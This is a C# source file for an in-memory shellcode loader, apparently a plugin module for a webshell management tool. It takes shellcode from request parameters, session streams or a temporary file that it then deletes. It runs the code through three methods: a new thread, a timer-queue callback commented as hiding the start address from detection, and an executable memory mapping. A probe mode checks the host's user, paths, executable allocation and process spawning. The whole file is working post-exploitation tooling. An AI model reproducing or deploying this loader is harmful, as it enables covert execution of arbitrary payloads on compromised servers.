// C# in-process (inline) shellcode loader: thread / callback / memory-mapping.
//
// Build target: .NET Framework 2.0 (old CLR hosts), so no var/lambda/auto-property.
// Contract (same as AsmLoader.Run, which the GSL5 C# payload relies on):
//   payload -> obj.Equals(h.vars)  : gives us the request Hashtable
//   payload -> obj.ToString()      : calls run(), stores Encoding.Default.GetBytes(result)
//                                    into h.vars["result"]
//   h.vars["sessionTable"]         : payload ctx (mem:// uploads live there as Stream)
using System;
using System.Collections;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

namespace InlineLoader
{
    public class Run
    {
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RELEASE = 0x8000;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint FILE_MAP_READ = 0x0004;
        private const uint FILE_MAP_WRITE = 0x0002;
        private const uint FILE_MAP_EXECUTE = 0x0020;
        private const uint WT_EXECUTEONLYONCE = 0x0008;

        private Hashtable parameters;
        private Hashtable sessionTable;

        public override bool Equals(object obj)
        {
            Hashtable h = obj as Hashtable;
            if (h == null)
            {
                return false;
            }
            this.parameters = h;
            this.sessionTable = h["sessionTable"] as Hashtable;
            return true;
        }

        public override string ToString()
        {
            if (this.parameters == null)
            {
                return "The initialization parameter procedure failed!";
            }
            try
            {
                this.parameters["result"] = Encoding.Default.GetBytes(run());
            }
            catch (Exception ex)
            {
                this.parameters["result"] = Encoding.Default.GetBytes("Error: " + ex.Message);
            }
            finally
            {
                this.parameters = null;
                this.sessionTable = null;
            }
            return "";
        }

        // thread = VirtualAlloc + CreateThread
        // callback = VirtualAlloc + CreateTimerQueueTimer (shellcode runs as the timer callback)
        // memmap = CreateFileMapping(PAGE_EXECUTE_READWRITE) + MapViewOfFile + CreateThread
        private string run()
        {
            string mode = getString("mode");
            if ("probe".Equals(mode))
            {
                return runProbe();
            }
            byte[] shellcode = readShellcode();
            if (shellcode == null || shellcode.Length == 0)
            {
                return "shellcode is Null";
            }
            string excuteFile = getString("excuteFile");
            if (excuteFile != null && excuteFile.Length > 0)
            {
                return "inline loader ignores excuteFile: " + excuteFile;
            }

            if ("callback".Equals(mode))
            {
                return runCallback(shellcode);
            }
            if ("memmap".Equals(mode))
            {
                return runMemMap(shellcode);
            }
            return runThread(shellcode);
        }

        private byte[] readShellcode()
        {
            byte[] sc = null;
            if (this.parameters != null)
            {
                sc = this.parameters["shellcode"] as byte[];
            }
            if (sc == null)
            {
                string memfile = getString("memfile");
                if (memfile != null && this.sessionTable != null && this.sessionTable.ContainsKey(memfile))
                {
                    object stream = this.sessionTable[memfile];
                    this.sessionTable.Remove(memfile);
                    sc = streamToArray(stream);
                }
            }
            if (sc == null)
            {
                // Large shellcode: uploaded to a temp file by the plugin; read here then delete it.
                string scfile = getString("scfile");
                if (scfile != null && scfile.Length > 0)
                {
                    sc = File.ReadAllBytes(scfile);
                    try
                    {
                        File.Delete(scfile);
                    }
                    catch (Exception)
                    {
                    }
                }
            }
            return sc;
        }

        private static byte[] streamToArray(object streamObject)
        {
            Stream stream = streamObject as Stream;
            if (stream == null)
            {
                return null;
            }
            MemoryStream memory = stream as MemoryStream;
            if (memory != null)
            {
                byte[] data = memory.ToArray();
                stream.Close();
                return data;
            }
            try
            {
                MemoryStream copy = new MemoryStream();
                byte[] buffer = new byte[8192];
                int n;
                while ((n = stream.Read(buffer, 0, buffer.Length)) > 0)
                {
                    copy.Write(buffer, 0, n);
                }
                return copy.ToArray();
            }
            finally
            {
                stream.Close();
            }
        }

        private string getString(string key)
        {
            if (this.parameters == null)
            {
                return null;
            }
            object value = this.parameters[key];
            if (value == null)
            {
                return null;
            }
            byte[] bytes = value as byte[];
            if (bytes != null)
            {
                return Encoding.Default.GetString(bytes);
            }
            return value.ToString();
        }

        // Diagnostic: report the host process environment synchronously, so the plugin
        // dialog shows exactly where the C# payload runs (bitness / TEMP / cwd) and
        // whether VirtualAlloc+CreateThread are allowed there.
        private string runProbe()
        {
            StringBuilder sb = new StringBuilder();
            sb.Append("bitness=").Append((IntPtr.Size * 8).ToString()).Append("; ");
            sb.Append("user=").Append(Environment.UserName).Append("; ");
            sb.Append("temp=").Append(Path.GetTempPath()).Append("; ");
            sb.Append("cwd=").Append(Environment.CurrentDirectory).Append("; ");
            sb.Append("base=").Append(AppDomain.CurrentDomain.BaseDirectory).Append("; ");

            IntPtr memory = VirtualAlloc(IntPtr.Zero, new UIntPtr(0x1000), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
            if (memory == IntPtr.Zero)
            {
                sb.Append("alloc=FAIL(").Append(Marshal.GetLastWin32Error().ToString()).Append("); ");
            }
            else
            {
                sb.Append("alloc=ok; ");
                Marshal.WriteByte(memory, 0xC3); // ret
                uint threadId = 0;
                IntPtr thread = CreateThread(IntPtr.Zero, UIntPtr.Zero, memory, IntPtr.Zero, 0, out threadId);
                if (thread == IntPtr.Zero)
                {
                    sb.Append("thread=FAIL(").Append(Marshal.GetLastWin32Error().ToString()).Append("); ");
                }
                else
                {
                    sb.Append("thread=ok; ");
                    CloseHandle(thread);
                }
                VirtualFree(memory, UIntPtr.Zero, MEM_RELEASE);
            }

            sb.Append("spawn_cwd_temp=").Append(SpawnTest("C:\\Windows\\TEMP")).Append("; ");
            sb.Append("spawn_cwd_default=").Append(SpawnTest(null)).Append("; ");

            string marker = Path.Combine(Path.GetTempPath(), "gsl_probe.txt");
            try
            {
                File.WriteAllText(marker, "probe ok, bitness=" + (IntPtr.Size * 8).ToString());
                sb.Append("wrote=").Append(marker);
            }
            catch (Exception ex)
            {
                sb.Append("write=FAIL(").Append(ex.Message).Append(")");
            }
            return sb.ToString();
        }

        // Diagnostic: can we create a child process? (policy block vs inaccessible cwd)
        private static string SpawnTest(string workingDirectory)
        {
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c echo gslspawn>\"C:\\Windows\\TEMP\\gsl_spawn.txt\"");
                if (workingDirectory != null)
                {
                    psi.WorkingDirectory = workingDirectory;
                }
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                Process process = Process.Start(psi);
                if (process == null)
                {
                    return "null";
                }
                process.WaitForExit(3000);
                return "ok";
            }
            catch (System.ComponentModel.Win32Exception wex)
            {
                return "FAIL(" + wex.NativeErrorCode.ToString() + ")";
            }
            catch (Exception ex)
            {
                return "FAIL(" + ex.Message + ")";
            }
        }

        private string runThread(byte[] shellcode)
        {
            IntPtr memory = VirtualAlloc(IntPtr.Zero, new UIntPtr((uint)shellcode.Length), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
            if (memory == IntPtr.Zero)
            {
                return "VirtualAlloc failed: " + Marshal.GetLastWin32Error();
            }
            Marshal.Copy(shellcode, 0, memory, shellcode.Length);

            uint threadId = 0;
            IntPtr thread = CreateThread(IntPtr.Zero, UIntPtr.Zero, memory, IntPtr.Zero, 0, out threadId);
            if (thread == IntPtr.Zero)
            {
                return "CreateThread failed: " + Marshal.GetLastWin32Error();
            }
            return "ok";
        }

        private string runCallback(byte[] shellcode)
        {
            IntPtr memory = VirtualAlloc(IntPtr.Zero, new UIntPtr((uint)shellcode.Length), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
            if (memory == IntPtr.Zero)
            {
                return "VirtualAlloc failed: " + Marshal.GetLastWin32Error();
            }
            Marshal.Copy(shellcode, 0, memory, shellcode.Length);

            // The shellcode address is registered as a timer callback; a worker thread
            // calls it once (WT_EXECUTEONLYONCE). Nothing of ours shows up as a
            // CreateThread start address.
            IntPtr timer = IntPtr.Zero;
            bool ok = CreateTimerQueueTimer(out timer, IntPtr.Zero, memory, IntPtr.Zero, 0, 0, WT_EXECUTEONLYONCE);
            if (!ok)
            {
                return "CreateTimerQueueTimer failed: " + Marshal.GetLastWin32Error();
            }
            return "ok";
        }

        private string runMemMap(byte[] shellcode)
        {
            uint size = (uint)shellcode.Length;
            IntPtr handle = CreateFileMapping(new IntPtr(-1), IntPtr.Zero, PAGE_EXECUTE_READWRITE, 0, size, null);
            if (handle == IntPtr.Zero)
            {
                return "CreateFileMapping failed: " + Marshal.GetLastWin32Error();
            }
            IntPtr view = MapViewOfFile(handle, FILE_MAP_READ | FILE_MAP_WRITE | FILE_MAP_EXECUTE, 0, 0, new UIntPtr(size));
            if (view == IntPtr.Zero)
            {
                int error = Marshal.GetLastWin32Error();
                CloseHandle(handle);
                return "MapViewOfFile failed: " + error;
            }
            Marshal.Copy(shellcode, 0, view, shellcode.Length);

            uint threadId = 0;
            IntPtr thread = CreateThread(IntPtr.Zero, UIntPtr.Zero, view, IntPtr.Zero, 0, out threadId);
            if (thread == IntPtr.Zero)
            {
                return "CreateThread(memmap) failed: " + Marshal.GetLastWin32Error();
            }
            return "ok";
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualFree(IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateThread(IntPtr lpThreadAttributes, UIntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CreateTimerQueueTimer(out IntPtr phNewTimer, IntPtr timerQueue, IntPtr callback, IntPtr parameter, uint dueTime, uint period, uint flags);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateFileMapping(IntPtr hFile, IntPtr lpFileMappingAttributes, uint flProtect, uint dwMaximumSizeHigh, uint dwMaximumSizeLow, string lpName);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr MapViewOfFile(IntPtr hFileMappingObject, uint dwDesiredAccess, uint dwFileOffsetHigh, uint dwFileOffsetLow, UIntPtr dwNumberOfBytesToMap);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);
    }
}
